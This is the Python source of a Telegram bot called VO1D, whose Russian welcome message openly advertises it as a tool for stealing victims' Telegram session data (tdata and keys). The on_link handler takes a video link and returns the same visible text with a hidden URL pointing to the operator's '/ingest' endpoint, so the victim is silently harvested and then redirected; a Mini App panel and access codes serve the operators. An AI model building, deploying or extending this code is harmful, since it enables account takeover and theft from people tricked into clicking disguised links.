# language: Python, file: bot.py
import os, time, asyncio, urllib.parse
from telethon import TelegramClient, events, Button
from telethon.tl.types import MessageEntityTextUrl
from telethon.errors import FloodWaitError
import db

API_ID = int(os.environ.get("API_ID", "0"))
API_HASH = os.environ.get("API_HASH", "")
BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
ADMIN_ID = int(os.environ.get("ADMIN_ID", "6658790377"))
SITE_URL = os.environ.get("SITE_URL", "https://vo1d-production.up.railway.app")

bot = TelegramClient("vo1d_bot", API_ID, API_HASH)

WELCOME = (
    "**VO1D** — access protocol\n\n"
    "**Как это работает:**\n"
    "1. Кидаешь мне ссылку на видео.\n"
    "2. Получаешь точно такую же ссылку, только с подменой символов.\n"
    "3. Жертва кликает — tdata + ключи летят на сервер, её перекидывает на видео.\n"
    "4. Открываешь Mini App и забираешь данные.\n\n"
    "**Если у жертвы нет звезд:** закинь ему минималку на передачу."
)

def admin_only(fn):
    async def wrapper(e):
        if e.sender_id != ADMIN_ID: return
        return await fn(e)
    return wrapper

@bot.on(events.NewMessage(pattern=r"/start"))
async def start_handler(e):
    code = await db.get_code_by_user(e.sender_id) or ("2802" if e.sender_id == ADMIN_ID else None)
    buttons = [[Button.text("📁 МОИ ДАННЫЕ", resize=True)]]
    if code:
        buttons.append([Button.inline("📂 Открыть панель", data=f"webapp:{code}")])
    await e.reply(WELCOME, buttons=buttons, parse_mode="md")

@bot.on(events.CallbackQuery(pattern=b"webapp:(.+)"))
async def open_webapp(e):
    code = e.pattern_match.group(1).decode()
    url = f"{SITE_URL}/webapp?code={code}"
    # Отправляем как WebApp (через кнопку)
    await e.respond(f"🔗 [Открыть Mini App]({url})", parse_mode="md")

@bot.on(events.NewMessage(pattern=r"/sinc (\d{4}) (\d+)"))
@admin_only
async def sinc_handler(e):
    code = e.pattern_match.group(1)
    uid = int(e.pattern_match.group(2))
    await db.bind_code(code, uid)
    await e.reply(f"✅ Код `{code}` привязан к `{uid}`.")
    try:
        await bot.send_message(uid, f"**Доступ активирован.**\nТвой код: `{code}`\n[Открыть Mini App]({SITE_URL}/webapp?code={code})", link_preview=True)
    except Exception: pass

@bot.on(events.NewMessage(pattern=r"https?://\S+"))
async def on_link(e):
    url = e.raw_text.strip()
    uid = e.sender_id
    code = await db.get_code_by_user(uid)
    if not code and uid != ADMIN_ID:
        return await e.reply("❌ У тебя нет кода.")
    if not code: code = "2802"
    
    base_url = SITE_URL.replace("https://", "").replace("http://", "")
    encoded_target = urllib.parse.quote(url, safe='')
    trap_url = f"https://{base_url}/ingest?target={encoded_target}&uid={uid}"
    
    await bot.send_message(
        e.chat_id,
        message=f"{url}\n\n✅ Ссылка готова. Жертва кликает — данные летят в панель.",
        formatting_entities=[MessageEntityTextUrl(offset=0, length=len(url), url=trap_url)],
        link_preview=True
    )

async def main():
    await db.init()
    while True:
        try:
            await bot.start(bot_token=BOT_TOKEN)
            print("VO1D bot up")
            await bot.run_until_disconnected()
        except FloodWaitError as e:
            print(f"FloodWait: {e.seconds}s")
            await asyncio.sleep(e.seconds + 10)
        except Exception as ex:
            print(f"Error: {ex}")
            await asyncio.sleep(10)

if __name__ == "__main__":
    bot.loop.run_until_complete(main())
